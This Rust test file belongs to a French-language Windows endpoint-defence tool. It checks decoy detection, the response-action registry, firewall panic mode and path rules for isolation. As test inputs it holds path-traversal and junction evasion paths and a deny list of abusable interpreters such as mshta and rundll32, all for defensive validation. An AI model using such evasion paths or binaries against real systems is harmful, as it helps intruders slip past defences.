    assert!(f.contains("Couverture.Nom(a.Collecte)") && f.contains("L.Mitre(a.Mitre)") && f.contains("L.T(a.Conseil)"));
    let g = include_str!("../../src/Gui.cs");
    assert!(g.contains("Couverture.Nom(a.Collecte)") && g.contains("L.Mitre(a.Mitre)") && g.contains("L.T(a.Conseil)"));
    assert!(include_str!("../../src/Incidents.cs").contains("Sujet = v(Couverture.Nom(c.Id))"));
    assert!(commun.contains("Decrire(EtatCollecte c)") && commun.contains("return Nom(c.Id) + \" \" + etat"));
    // Sysmon facultatif : ligne neutre avec la vraie conséquence (WMI partiel, PRC-001 à PRC-005 dégradées), jamais
    // retiré du bandeau (prérelecture de #238, D1)
    assert!(commun.contains("SysmonRemplaceParWmi(e, c) ? L.T(\"Sysmon (facultatif) absent : WMI le remplace"), "ligne neutre de Sysmon");
    assert!(commun.contains("w.Etat == \"Active\" || w.Etat == \"Partielle\""));
    // Chaque nom de collecte a sa traduction anglaise
    let valeurs = regex::Regex::new(r#"\{ "[A-Za-z]+", "([^"]+)" \}"#).unwrap();
    let mut n = 0;
    for c in valeurs.captures_iter(noms) {
        assert!(langue.contains(&format!("{{ \"{}\", \"", &c[1])), "nom de collecte sans traduction : {}", &c[1]);
        n += 1;
    }
    assert_eq!(n, crate::collectes::TOUTES.len(), "noms lus");
}

/// Décision du mainteneur : hors d'un dossier fermé aux comptes standard, jamais « connu »
#[test]
fn leurre_connu_seulement_dans_un_dossier_ferme() {
    use crate::vol_donnees::dossier_ferme as f;
    let d = dossiers_de_test();
    for ok in [r"C:\Program Files\Dropbox\Client\Dropbox.exe", r"c:\program files (x86)\x\y.exe", r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe",
               r"C:\Windows\System32\SearchIndexer.exe", r"c:\windows\syswow64\vssvc.EXE"] {
        assert!(f(ok, &d), "{ok}");
    }
    for ko in [r"C:\Users\x\AppData\Local\Microsoft\OneDrive\OneDrive.exe", r"C:\Users\x\AppData\Local\Temp\onedrive.exe", r"C:\Windows\Temp\onedrive.exe",
               r"C:\Windows\onedrive.exe", r"C:\Windows\System32\Tasks\onedrive.exe", r"C:\Windows\System32\spool\drivers\color\vssvc.exe",
               r"C:\Program Files Evil\onedrive.exe", r"C:\Program Files\..\Users\x\onedrive.exe", r"C:\Program Files\WindowsApps\Editeur_1\onedrive.exe",
               r"C:\ProgramData\onedrive.exe", r"C:\ProgramData\Microsoft\Windows Defender\Platform2\MsMpEng.exe", r"\\serveur\partage\onedrive.exe", ""] {
        assert!(!f(ko, &d), "{ko}");
    }
}

#[test]
fn leurre_connu_nom_editeur_et_dossier() {
    use crate::vol_donnees::leurre_connu as c;
    let d = dossiers_de_test();
    let lue = std::cell::Cell::new(false);
    let oui = |_: &[&str]| { lue.set(true); true };
    let non = |_: &[&str]| false;
    assert!(c(r"C:\Program Files\Veeam\VeeamAgent.exe", &d, &oui));
    assert!(!c(r"C:\Program Files\Veeam\VeeamAgent.exe", &d, &non), "non signé par l'éditeur attendu");
    assert!(!c(r"C:\Program Files\Editeur\autre.exe", &d, &oui), "nom hors de la liste");
    lue.set(false);
    assert!(!c(r"C:\Users\x\AppData\Local\Temp\veeamagent.exe", &d, &oui), "copie signée dans un dossier ouvert");
    assert!(!lue.get(), "signature non lue hors d'un dossier fermé");
    // Nom exact (décision du mainteneur) : ni plus long, ni extension différente de sens
    assert!(!c(r"C:\Program Files\Editeur\arqanything.exe", &d, &oui), "début de nom");
    assert!(!c(r"C:\Program Files\Editeur\veeamagent-x.exe", &d, &oui), "début de nom");
    assert!(!c(r"C:\Program Files\Editeur\xveeamagent.exe", &d, &oui), "fin de nom");
    assert!(c(r"C:\Program Files\Arq\ARQ.EXE", &d, &oui), "sans la casse");
    assert!(c(r"C:\Program Files\Veeam\Veeam.EndPoint.Service.exe", &d, &oui), "nom avec des points");
    // Le couple : l'éditeur attendu est bien celui du nom
    let veeam = |e: &[&str]| e.contains(&"Veeam Software Group GmbH");
    assert!(c(r"C:\Program Files\Veeam\VeeamAgent.exe", &d, &veeam));
    assert!(!c(r"C:\Program Files\Acronis\acronis.exe", &d, &veeam));
}

/// Revue externe du 2026-11-21, défaut 4 : le scénario de VM exerce les droits et le jeton réels (trois cas)
#[test]
fn leurre_connu_exerce_en_vm() {
    let q = include_str!("../../tests/integration/quarantaine.ps1");
    for t in ["'Logiciel connu : signé, dossier fermé, compte privilégié : alerte Info, jamais suspendu'",
        "'Logiciel connu : même programme dans un dossier ouvert aux utilisateurs : suspendu'",
        "'Logiciel connu : même programme fermé, lancé par le compte standard : suspendu'"] {
        assert!(q.contains(t), "{t}");
    }
    assert!(q.contains("-Subject 'CN=Veeam Software Group GmbH'") && q.contains("'veeamagent.exe'"), "nom et éditeur de la liste");
    assert!(q.contains("Remove-Item -Force -ErrorAction SilentlyContinue"), "racine de test retirée");
    // S113-05 : la vraie confirmation élevée, signé puis non signé, texte lu par UI Automation, rien envoyé
    assert!(q.contains("'--commande-fichier'") && q.contains(r"'deR4Tizer \((administrator|administrateur)\)'"), "confirmation élevée lue en VM");
    assert!(q.contains("'CN=deR4Tizer essai editeur'") && q.contains("aucune signature intégrée valide|no valid embedded signature"));
    // S235-01 : racines de test sur machine jetable seulement, clé non exportable, nettoyage dans un finally
    assert_eq!(q.matches("-not (Machine-Jetable)").count(), 2, "garde sur les deux blocs");
    assert_eq!(q.matches("-KeyExportPolicy NonExportable").count(), 2);
    assert!(q.contains("Remove-Item $dossierFerme, $dossierOuvert, $cer -Recurse") && q.contains("Remove-Item $dossierConf, $cerConf -Recurse"));
}

/// Revue externe du 2026-11-21, défaut 3 : les clients de synchronisation qui tournent sous le compte de l'utilisateur
/// ne sont plus dans la liste (ils ne pouvaient plus être « connus » depuis S110-14) : la liste ne ment plus
#[test]
fn leurre_liste_sans_clients_de_synchronisation_utilisateur() {
    use crate::vol_donnees::leurre_connu as c;
    let d = dossiers_de_test();
    let oui = |_: &[&str]| true;
    for exe in [r"C:\Program Files\Microsoft OneDrive\OneDrive.exe", r"C:\Program Files\Microsoft OneDrive\FileCoAuth.exe",
        r"C:\Program Files\Dropbox\Client\Dropbox.exe", r"C:\Program Files\Google\Drive File Stream\GoogleDriveFS.exe",
        r"C:\Program Files\Nextcloud\nextcloud.exe", r"C:\Program Files\ownCloud\owncloud.exe", r"C:\Program Files\Synology\SynologyDriveClient.exe",
        r"C:\Program Files\iCloud\iCloud.exe", r"C:\Program Files\iCloud\iCloudDrive.exe", r"C:\Program Files\iCloud\iCloudServices.exe",
        r"C:\Program Files\MEGAsync\MEGAsync.exe", r"C:\Program Files\Box\Box.exe", r"C:\Program Files\Box\BoxSync.exe"] {
        assert!(!c(exe, &d, &oui), "{exe} encore dans la liste");
    }
    let src = include_str!("vol_donnees.rs");
    let liste = &src[src.find("const LEURRES_AUTORISES").unwrap()..];
    let liste = &liste[..liste.find("];").unwrap()];
    for n in ["\"onedrive\"", "\"dropbox\"", "\"box\"", "\"megasync\""] {
        assert!(!liste.contains(n), "{n} dans LEURRES_AUTORISES");
    }
}

// ------------------------------------------------------------ phase 6, PR 6.4 : registre, échéances, relances

/// Le test central du dossier : une échéance ne lève jamais une suspension, une isolation ni le mode panique
#[test]
fn echeance_jamais_levee_pour_suspension_isolation_panique() {
    use crate::politique::{EtatAction, Historique, Sorte::*};
    let mut h = Historique::default();
    for (i, s) in [SuspensionAuto, Suspension, Isolation, Panique].iter().enumerate() {
        h.ouvrir(*s, &format!("c{i}"), Some(i as u32 + 10), Some(5), S0);
    }
    // Un an de relances : toujours actives
    for jour in 0..365u64 {
        let _ = h.relances(S0 + jour * 86_400 + 3600 * 5);
    }
    assert!(h.actions.iter().all(|a| a.etat == EtatAction::Active), "aucune levée");
    assert_eq!(h.actions.len(), 4);
}

#[test]
fn echeance_relance_periodique() {
    use crate::politique::{calendrier, Effet, Historique, Sorte::*};
    for (s, premiere, periode, niveau) in [(SuspensionAuto, 7_200u64, 86_400u64, "Critique"), (Suspension, 86_400, 86_400, "Alerte"), (Isolation, 604_800, 604_800, "Alerte"), (Panique, 14_400, 86_400, "Critique"),
        (Quarantaine, 2_592_000, 2_592_000, "Info"), (BlocageManuel, 7_776_000, 7_776_000, "Info")] {
        assert_eq!(calendrier(s), (premiere, periode, niveau), "{s:?} : D6-3");
        let mut h = Historique::default();
        h.ouvrir(s, "c", None, None, S0);
        assert!(h.relances(S0 + premiere - 1).is_empty(), "{s:?} : avant l'échéance");
        let r = h.relances(S0 + premiere);
        assert_eq!(r.len(), 1, "{s:?} : à l'échéance");
        assert_eq!(r[0].1, Effet::Relancer { niveau }, "{s:?}");
        assert!(h.relances(S0 + premiere + 10).is_empty(), "{s:?} : pas de doublon");
        assert!(h.relances(S0 + premiere + periode - 1).is_empty(), "{s:?} : avant la période");
        assert_eq!(h.relances(S0 + premiere + periode).len(), 1, "{s:?} : une période après");
        assert_eq!(h.actions[0].relances, 2);
    }
}

#[test]
fn registre_ouvrir_clore_terminer() {
    use crate::politique::{EtatAction::*, Historique, Sorte::*};
    let mut h = Historique::default();
    h.ouvrir(SuspensionAuto, r"C:\P.exe", Some(7), Some(100), S0);
    h.ouvrir(SuspensionAuto, r"c:\p.exe", Some(7), Some(100), S0 + 1);
    assert_eq!(h.actions.len(), 1, "même processus : pas de doublon");
    h.ouvrir(SuspensionAuto, r"C:\P.exe", Some(7), Some(101), S0 + 2);
    assert_eq!(h.actions.len(), 2, "PID réutilisé : une autre action");
    // Reprise d'un processus : seulement celui-là
    assert_eq!(h.clore(&[Suspension, SuspensionAuto], None, Some((7, 100)), Levee), 1);
    assert_eq!(h.actions.iter().filter(|a| a.etat == Active).count(), 1);
    // Fin naturelle : identité qui ne correspond plus
    assert_eq!(h.terminer_disparus(&|p, c| p == 7 && c == 100), 1);
    assert!(h.actions.iter().all(|a| a.etat != Active));
    // Isolation et panique : par cible, sans processus
    h.ouvrir(Isolation, r"C:\Q.exe", None, None, S0);
    h.ouvrir(Isolation, r"C:\R.exe", None, None, S0);
    h.ouvrir(Panique, "poste", None, None, S0);
    assert_eq!(h.clore(&[Isolation], Some(r"c:\q.EXE"), None, Levee), 1);
    assert_eq!(h.terminer_disparus(&|_, _| false), 0, "isolation et panique ne disparaissent pas d'elles-mêmes");
    assert_eq!(h.clore(&[Panique], None, None, Levee), 1);
    assert_eq!(h.actions.iter().filter(|a| a.etat == Active).count(), 1, "R reste isolé");
    // Une action close n'est plus relancée
    assert!(h.relances(S0 + 10 * 604_800).iter().all(|(a, _)| a.cible == r"c:\r.exe"));
}

/// Audit de #110, S110-06 : la reprise d'un interpréteur ou d'un programme de Windows ne donne pas d'exception de 7 jours
#[test]
fn reprise_sans_exception_pour_interpreteur() {
    use crate::politique::exception_permise as e;
    let w = r"C:\Windows";
    assert!(e(r"C:\Users\a\outil.exe", w));
    assert!(e(r"C:\Program Files\Editeur\app.exe", w));
    for x in [r"C:\Users\a\powershell.exe", r"C:\Users\a\PWSH.EXE", r"C:\Program Files\Python312\python.exe", r"D:\outils\node.exe",
              r"C:\Users\a\cmd.exe", r"C:\Users\a\rundll32.exe", r"C:\Users\a\mshta.exe", r"C:\Program Files\Java\bin\javaw.exe"] {
        assert!(!e(x, w), "interpréteur : {x}");
    }
    for x in [r"C:\Windows\notepad.exe", r"c:\windows\System32\dllhost.exe", r"C:\Windows\Temp\x.exe"] {
        assert!(!e(x, w), "dossier Windows : {x}");
    }
    assert!(e(r"C:\WindowsApps\x.exe", w), "préfixe du nom seulement : pas sous Windows");
    assert!(e(r"C:\Users\a\powershell-outil.exe", w), "nom voisin");
    assert!(!e(r"C:\Users\a\outil.exe", ""), "dossier Windows inconnu : non");
    // S127-01 : liste complétée, versions de Python
    for x in ["py.exe", "pyw.exe", "python3.exe", "python3.12.exe", "pythonw3.11.exe", "dotnet.exe", "deno.exe", "bun.exe", "AutoHotkey64.exe", "AutoIt3.exe", "powershell_ise.exe"] {
        assert!(!e(&format!(r"C:\Users\a\{x}"), w), "{x}");
    }
    assert!(e(r"C:\Users\a\python-outil.exe", w) && e(r"C:\Users\a\pythonista.exe", w), "noms voisins de python");
    // Limite écrite : une copie renommée garde l'exception
    assert!(e(r"C:\Users\a\maj.exe", w));
    assert!(!e("", w));
}

#[test]
fn registre_borne() {
    use crate::politique::{EtatAction::*, Historique, Sorte::*};
    let mut h = Historique::default();
    for i in 0..600u32 {
        h.ouvrir(Quarantaine, &format!("c{i}"), None, None, S0 + i as u64);
    }
    assert_eq!(h.actions.iter().filter(|a| a.etat == Active).count(), 500);
    assert!(h.actions.iter().any(|a| a.cible == "c599"), "les plus récentes restent");
    for i in 0..200u32 {
        h.clore(&[Quarantaine], Some(&format!("c{}", 100 + i)), None, Levee);
    }
    assert!(h.actions.iter().filter(|a| a.etat != Active).count() <= 100);
    let lu: Historique = serde_json::from_str(r#"{"Traces":[]}"#).unwrap();
    assert!(lu.actions.is_empty(), "historique d'avant cette version");
    // Trop d'actives : ce sont les plus anciennes actives qui sortent, pas les closes
    let mut h = Historique::default();
    for i in 0..10u32 {
        h.ouvrir(Isolation, &format!("ancienne{i}"), None, None, S0);
        h.clore(&[Isolation], Some(&format!("ancienne{i}")), None, Levee);
    }
    for i in 0..510u32 {
        h.ouvrir(BlocageManuel, &format!("n{i}"), None, None, S0 + 1);
    }
    assert_eq!(h.actions.iter().filter(|a| a.etat != Active).count(), 10, "closes gardées");
    assert_eq!(h.actions.iter().filter(|a| a.etat == Active).count(), 500);
    // S115-01 : panique, isolation et suspension manuelle ne sortent jamais, même les plus anciennes
    let mut h = Historique::default();
    h.ouvrir(Panique, "poste", None, None, S0);
    h.ouvrir(Isolation, "iso", None, None, S0);
    h.ouvrir(Suspension, "manuelle", Some(1), Some(1), S0);
    for i in 0..600u32 {
        h.ouvrir(SuspensionAuto, &format!("a{i}"), Some(i + 10), Some(1), S0 + 1 + i as u64);
    }
    // S116-02 : parmi les suspensions automatiques, les plus récentes sortent ; la première reste suivie
    for c in ["poste", "iso", "manuelle", "a0", "a1"] {
        assert!(h.actions.iter().any(|a| a.cible == c && a.etat == Active), "{c} toujours suivi");
    }
    assert!(!h.actions.iter().any(|a| a.cible == "a599"), "la plus récente sort");
    assert_eq!(h.evincees, 103, "600 + 3 - 500 suspensions automatiques sorties, comptées");
    let texte = h.signal_registre_plein().expect("dit une fois");
    assert!(texte.contains("103 suspension") && texte.contains("toujours suspendues") && texte.contains("premières") && texte.contains("0 quarantaine"), "{texte}");
    assert_eq!(h.signal_registre_plein(), None, "pas deux fois dans le même épisode");
    h.ouvrir(SuspensionAuto, "b0", Some(9999), Some(1), S0 + 700);
    assert_eq!(h.signal_registre_plein(), None, "toujours le même épisode");
    for i in 0..10u32 {
        h.clore(&[SuspensionAuto], Some(&format!("a{i}")), None, Levee);
    }
    assert_eq!(h.signal_registre_plein(), None, "sous la borne : épisode fini");
    assert_eq!((h.evincees, h.plein_signale), (0, false));
    for i in 0..20u32 {
        h.ouvrir(SuspensionAuto, &format!("c{i}"), Some(20_000 + i), Some(1), S0 + 800 + i as u64);
    }
    assert!(h.signal_registre_plein().is_some(), "nouvel épisode : dit de nouveau");
    // Les quarantaines et blocages manuels (Info) sortent avant toute suspension automatique
    let mut h = Historique::default();
    h.ouvrir(SuspensionAuto, "vraie", Some(1), Some(1), S0);
    for i in 0..499u32 {
        h.ouvrir(SuspensionAuto, &format!("j{i}"), Some(i + 10), Some(1), S0 + 1);
    }
    h.ouvrir(Quarantaine, "q", None, None, S0 + 2);
    assert!(!h.actions.iter().any(|a| a.cible == "q") && h.actions.iter().any(|a| a.cible == "j498"), "la quarantaine sort d'abord");
    assert_eq!((h.evincees, h.evincees_info), (0, 1));
    // Relecture de #127, R2 : une sortie d'Info seule est dite aussi
    let texte = h.signal_registre_plein().expect("Info sortie : dite");
    assert!(texte.contains("1 quarantaine(s) ou blocage(s) manuel(s), toujours en place") && texte.contains("0 suspension"), "{texte}");
    // Rien d'évinçable : la borne est dépassée plutôt que de perdre une isolation
    let mut h = Historique::default();
    for i in 0..510u32 {
        h.ouvrir(Isolation, &format!("i{i}"), None, None, S0);
    }
    assert_eq!(h.actions.len(), 510);
}

/// Audit de #115, S115-02, S115-03, S115-06 ; relecture, P3
#[test]
fn registre_relances_groupees_et_texte() {
    use crate::politique::{regrouper_relances as g, Historique, Sorte::*};
    let mut h = Historique::default();
    for i in 0..30u32 {
        h.ouvrir(SuspensionAuto, &format!("p{i}.exe"), Some(i + 1), Some(1), S0);
    }
    h.ouvrir(Panique, "poste", None, None, S0);
    h.ouvrir(Suspension, "m.exe", Some(99), Some(1), S0);
    let t = S0 + 86_400;
    let r = h.relances(t);
    assert_eq!(r.len(), 32);
    let a = g(&r, t);
    assert_eq!(a.len(), 3, "une alerte par sorte");
    let auto = a.iter().find(|x| x.raisons.contains("p0.exe")).unwrap();
    assert!(auto.raisons.starts_with("30 actions de ce type toujours en cours, dont : p0.exe, p1.exe, p2.exe, p3.exe, p4.exe. "), "{}", auto.raisons);
    assert!(!auto.raisons.contains("p5.exe"), "5 cibles nommées au plus");
    assert!(auto.raisons.contains("il peut avoir été repris hors de deR4Tizer"), "S115-03");
    let seule = a.iter().find(|x| x.raisons.contains("m.exe")).unwrap();
    assert!(!seule.raisons.contains("actions de ce type"), "une seule : texte simple");
    assert!(seule.raisons.contains("il peut avoir été repris hors de deR4Tizer"));
    let panique = a.iter().find(|x| x.raisons.contains("PANIQUE")).unwrap();
    assert!(!panique.raisons.contains("repris hors"), "pas pour la panique");
    assert!(g(&[], t).is_empty());
    // Clé bornée (S115-06) et déclencheur (P3)
    let mut h = Historique::default();
    h.ouvrir(Isolation, &"A".repeat(40_000), None, None, S0);
    assert_eq!(h.actions[0].cible.chars().count(), 1024);
    assert_eq!(h.actions[0].declencheur, "administrateur");
    h.ouvrir(SuspensionAuto, "x", Some(1), Some(1), S0);
    assert_eq!(h.actions[1].declencheur, "automatique : leurre");
    let lu: crate::politique::ActionEnCours = serde_json::from_str(&serde_json::to_string(&h.actions[0]).unwrap().replace(",\"Declencheur\":\"administrateur\"", "")).unwrap();
    assert_eq!(lu.declencheur, "", "action d'avant cette version");
}

#[test]
fn registre_alerte_relance() {
    use crate::politique::{alerte_relance, Historique, Sorte::*};
    let mut h = Historique::default();
    h.ouvrir(Panique, "poste", None, None, S0);
    let r = h.relances(S0 + 4 * 3600 + 120);
    let a = alerte_relance(&r[0].0, "Critique", S0 + 4 * 3600 + 120);
    assert_eq!((a.regle.as_str(), a.niveau.as_str()), ("REP-001", "Critique"));
    assert!(a.raisons.contains("4 h 02 min") && a.raisons.contains("jamais levé automatiquement") && a.raisons.contains("PANIQUE"), "{}", a.raisons);
}

/// D6-4 et audit de #109, S109-04
#[test]
fn blocages_echeances_ips_et_manquantes() {
    use crate::commun::Blocage;
    use crate::moniteur::{duree_blocage_auto as d, poser_echeances_manquantes as p};
    use crate::politique::Genre::*;
    assert_eq!(d(BlocageIps), 86_400);
    assert_eq!(d(BlocageListe), 7 * 86_400);
    let b = |r: &str, e: &str| Blocage { type_: "parefeu".into(), cible: "c".into(), raison: r.into(), date: String::new(), expire: e.into() };
    let mut l = vec![b("blocage automatique : Feodo", ""), b("blocage automatique : Feodo", "2099-01-01 00:00:00"), b("blocage manuel", "")];
    l.push(b("IPS : scan de ports", ""));
    assert_eq!(p(&mut l, "2026-11-09 10:00:00", "2026-11-03 10:00:00"), 2);
    assert_eq!(l[0].expire, "2026-11-09 10:00:00");
    assert_eq!(l[1].expire, "2099-01-01 00:00:00", "échéance existante gardée");
    assert!(l[2].expire.is_empty(), "un blocage manuel reste sans échéance");
    assert_eq!(l[3].expire, "2026-11-03 10:00:00", "IPS d'avant l'échéance : 24 h (S115-05)");
}

/// Passage en VM de #115 : un processus arrêté dont un autre programme garde le handle restait « actif » au registre
#[test]
fn registre_processus_arrete_meme_avec_un_handle_ouvert() {
    use crate::natif::processus_encore_la as l;
    assert!(l(Ok((Some(100), Some(259))), 100), "en cours");
    assert!(!l(Ok((Some(100), Some(1))), 100), "arrêté, objet encore ouvert par un autre programme");
    assert!(!l(Ok((Some(100), None)), 100), "code de sortie illisible : pas une preuve de vie");
    assert!(!l(Ok((Some(101), Some(259))), 100), "PID réutilisé");
    assert!(!l(Ok((None, Some(259))), 100), "heure illisible");
    assert!(!l(Err(87), 100), "processus inexistant");
    assert!(l(Err(5), 100), "accès refusé : pas une preuve de fin (S115-04)");
}

/// Pare-feu simulé pour le mode panique (PR 6.5)
#[derive(Default)]
struct PareFeuSimule {
    regles: std::cell::RefCell<Vec<(String, bool)>>,
    refuse_ajout: Option<&'static str>,
    inactive_apres_ajout: Option<&'static str>,
    retrait_impossible: bool,
}

impl crate::reponse::PareFeuPanique for PareFeuSimule {
    fn ajouter(&self, nom: &str, _: bool, adresses: &str) -> Result<(), String> {
        assert!(!adresses.is_empty());
        if self.refuse_ajout == Some(nom) {
            return Err("refusé".into());
        }
        self.regles.borrow_mut().push((nom.to_string(), self.inactive_apres_ajout != Some(nom)));
        Ok(())
    }
    fn retirer(&self, nom: &str) {
        if !self.retrait_impossible {
            self.regles.borrow_mut().retain(|(n, _)| n != nom);
        }
    }
    fn presente(&self, nom: &str) -> bool {
        self.regles.borrow().iter().any(|(n, actif)| n == nom && *actif)
    }
}

const PS: &str = "deR4Tizer PANIQUE (sortant)";
const PE: &str = "deR4Tizer PANIQUE (entrant)";

#[test]
fn panique_transactionnelle_echec_seconde_regle() {
    use crate::reponse::activer_panique;
    let drapeau = std::cell::Cell::new(false);
    let ecrire = || { drapeau.set(true); Ok(()) };
    // Seconde règle refusée : la première est retirée, drapeau non écrit
    let pf = PareFeuSimule { refuse_ajout: Some(PE), ..Default::default() };
    assert!(activer_panique(&pf, "1.0.0.0-9.255.255.255", &ecrire).is_err());
    assert!(pf.regles.borrow().is_empty(), "aucune règle ne reste");
    assert!(!drapeau.get(), "drapeau non écrit");
    // Règle posée mais inactive : même chose
    let pf = PareFeuSimule { inactive_apres_ajout: Some(PS), ..Default::default() };
    let e = activer_panique(&pf, "a", &ecrire).unwrap_err();
    assert!(e.contains("absente ou inactive"), "{e}");
    assert!(pf.regles.borrow().is_empty() && !drapeau.get());
    // Drapeau impossible à écrire : les règles sont retirées
    let pf = PareFeuSimule::default();
    assert!(activer_panique(&pf, "a", &|| Err("disque".into())).is_err());
    assert!(pf.regles.borrow().is_empty(), "jamais moitié posé");
    // Retrait impossible après un échec : l'erreur le dit
    let pf = PareFeuSimule { refuse_ajout: Some(PE), retrait_impossible: true, ..Default::default() };
    assert!(activer_panique(&pf, "a", &ecrire).unwrap_err().contains("état incertain"));
    // Cas nominal : deux règles, puis le drapeau ; une règle déjà là n'est pas doublée
    let pf = PareFeuSimule::default();
    pf.regles.borrow_mut().push((PS.into(), true));
    assert!(activer_panique(&pf, "a", &ecrire).is_ok());
    assert!(drapeau.get());
    assert_eq!(pf.regles.borrow().len(), 2);
}

#[test]
fn panique_desactivation_verifiee() {
    use crate::reponse::desactiver_panique;
    let efface = std::cell::Cell::new(false);
    let effacer = || { efface.set(true); Ok(()) };
    let pf = PareFeuSimule { retrait_impossible: true, ..Default::default() };
    pf.regles.borrow_mut().push((PS.into(), true));
    let e = desactiver_panique(&pf, &effacer).unwrap_err();
    assert!(e.contains(PS) && e.contains("état incertain"), "{e}");
    assert!(!efface.get(), "drapeau gardé tant qu'une règle reste");
    let pf = PareFeuSimule::default();
    pf.regles.borrow_mut().extend([(PS.to_string(), true), (PE.to_string(), true)]);
    assert!(desactiver_panique(&pf, &effacer).is_ok());
    assert!(efface.get() && pf.regles.borrow().is_empty());
    assert!(desactiver_panique(&PareFeuSimule::default(), &|| Err("x".into())).is_err(), "drapeau non effacé : erreur");
}

#[test]
fn panique_etat_effectif_sur_les_regles() {
    use crate::reponse::{etat_panique_de as e, EtatPanique::*};
    let pf = PareFeuSimule::default();
    assert_eq!(e(&pf, false), Inactive);
    assert_eq!(e(&pf, true), Incertaine, "drapeau sans règle : pas « actif »");
    pf.regles.borrow_mut().push((PS.into(), true));
    assert_eq!(e(&pf, true), Incertaine, "une seule règle");
    assert_eq!(e(&pf, false), Incertaine, "règle sans drapeau");
    pf.regles.borrow_mut().push((PE.into(), false));
    assert_eq!(e(&pf, true), Incertaine, "règle désactivée");
    pf.regles.borrow_mut()[1].1 = true;
    assert_eq!(e(&pf, true), Active);
    assert_eq!((Active.texte(), Inactive.texte(), Incertaine.texte()), ("active", "inactive", "incertaine"));
}

#[test]
fn panique_alerte_rep_003() {
    use crate::moniteur::alerte_panique as a;
    use crate::reponse::EtatPanique::*;
    let x = a(true, "refusé", Inactive);
    assert_eq!((x.regle.as_str(), x.niveau.as_str()), ("REP-003", "Critique"));
    assert!(x.raisons.contains("NON activé") && x.raisons.contains("refusé") && x.raisons.contains("état d'avant"), "{}", x.raisons);
    let x = a(false, "règle restée", Incertaine);
    assert!(x.raisons.contains("NON désactivé") && x.raisons.contains("incertaine") && x.raisons.contains("Rétablir Internet"), "{}", x.raisons);
    // Préparation : seulement pour l'activation
    let c = |v: &str| crate::commun::Commande { action: Some("panique".into()), valeur: Some(v.into()), ..Default::default() };
    assert!(crate::moniteur::preparer(&c("off")).epargnees.is_none());
    assert!(crate::moniteur::preparer(&crate::commun::Commande { action: Some("tuer".into()), ..Default::default() }).epargnees.is_none());
}

/// Relecture de #117, P1 : REP-003 quand l'état devient incertain hors d'une commande
#[test]
fn panique_devenue_incertaine_alerte() {
    use crate::moniteur::{alerte_panique_incertaine, panique_devenue_incertaine as d};
    use crate::reponse::EtatPanique::*;
    assert!(d(Active, Incertaine) && d(Inactive, Incertaine));
    assert!(!d(Incertaine, Incertaine), "une seule alerte");
    assert!(!d(Active, Active) && !d(Active, Inactive) && !d(Incertaine, Inactive));
    let a = alerte_panique_incertaine();
    assert_eq!((a.regle.as_str(), a.niveau.as_str()), ("REP-003", "Critique"));
    assert!(a.raisons.contains("Rétablir Internet") && !a.raisons.contains("  "), "{}", a.raisons);
}

/// PR 6.6 : le refus du dossier Windows porte sur le chemin final
#[test]
fn isolation_chemin_final_dans_windows_refuse() {
    use crate::reponse::{chemin_dos, isolation_permise as p};
    let w = r"C:\WINDOWS";
    assert!(p(r"\\?\C:\Windows\System32\cmd.exe", w).is_err(), "System32");
    assert!(p(r"\\?\C:\WINDOWS", w).is_err(), "le dossier lui-même");
    assert!(p(r"\\?\c:\windows\explorer.exe", w).is_err(), "casse");
    assert_eq!(p(r"\\?\C:\WindowsApps\x.exe", w).unwrap(), r"C:\WindowsApps\x.exe", "préfixe du nom seulement : pas sous Windows");
    assert_eq!(p(r"\\?\C:\Users\a\outil.exe", r"C:\Windows\").unwrap(), r"C:\Users\a\outil.exe");
    assert!(p(r"\\?\UNC\serveur\partage\x.exe", w).is_err(), "réseau");
    assert!(p(r"\\?\Volume{0123}\x.exe", w).is_err(), "volume sans lettre");
    assert!(p(r"\\?\C:\Users\a\x.exe", "").is_err(), "dossier Windows inconnu : refus");
    assert_eq!(chemin_dos(r"D:\x.exe").as_deref(), Some(r"D:\x.exe"));
    assert!(chemin_dos("C:").is_none() && chemin_dos("").is_none());
    // Sur disque : une jonction vers System32 plus haut dans le chemin est résolue, puis refusée ; un programme ordinaire passe
    let d = std::env::temp_dir().join(format!("d4t-iso-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    jonction(&d.join("j"), std::path::Path::new(&crate::natif::dossier_systeme()));
    let e = crate::reponse::chemin_final_a_isoler(&d.join("j").join("cmd.exe").to_string_lossy()).unwrap_err();
    // Depuis la relecture de #119 (R1), refusé avant même d'ouvrir : un dossier du chemin est un lien
    assert!(e.contains("lien") && e.contains("chemin réel"), "{e}");
    // La jonction elle-même, un dossier : jamais isolable (ouverte comme fichier, refusée)
    let e = crate::reponse::chemin_final_a_isoler(&d.join("j").to_string_lossy()).unwrap_err();
    assert!(e.starts_with("Refusé"), "{e}");
    std::fs::write(d.join("outil.exe"), b"x").unwrap();
    let ok = crate::reponse::chemin_final_a_isoler(&d.join("outil.exe").to_string_lossy()).unwrap();
    assert!(crate::natif::meme_chemin(&ok, &crate::natif::forme_longue(&d.join("outil.exe")).to_string_lossy()), "{ok}");
    assert!(!ok.starts_with(r"\\?\"), "règle posée sans préfixe");
    assert!(crate::reponse::chemin_final_a_isoler(&d.join("absent.exe").to_string_lossy()).unwrap_err().contains("introuvable"));
    assert!(crate::reponse::chemin_final_a_isoler(" ").is_err());
    let _ = std::fs::remove_dir(d.join("j"));
    let _ = std::fs::remove_dir_all(&d);
}

/// Relecture de #118, R1 : refus sur le texte avant toute ouverture ; audit de #118, S118-01 : isolation revérifiée
#[test]
fn isolation_reverifiee_et_refus_avant_ouverture() {
    use crate::reponse::{chemin_final_a_isoler as c, decision_isolation as d, EtatIsolation::*};
    for x in [r"\\serveur\partage\x.exe", r"\\.\pipe\x", r"\\?\UNC\serveur\p\x.exe", r"\\?\GLOBALROOT\x", "relatif.exe", "C:/x.exe"] {
        assert!(c(x).unwrap_err().contains("lecteur local"), "{x}");
    }
    let w = r"C:\Windows";
    assert_eq!(d(r"C:\Users\a\x.exe", &Ok(Some(r"\\?\C:\Users\a\X.exe".into())), w), Valable);
    assert_eq!(d(r"C:\Users\a\x.exe", &Ok(None), w), Absent, "absent : la règle reste");
    assert_eq!(d(r"C:\Users\a\x.exe", &Err("verrou".into()), w), Illisible);
    assert_eq!(d(r"C:\Users\a\d\svchost.exe", &Ok(Some(r"\\?\C:\Windows\System32\svchost.exe".into())), w), Detournee(r"\\?\C:\Windows\System32\svchost.exe".into()), "jonction vers System32");
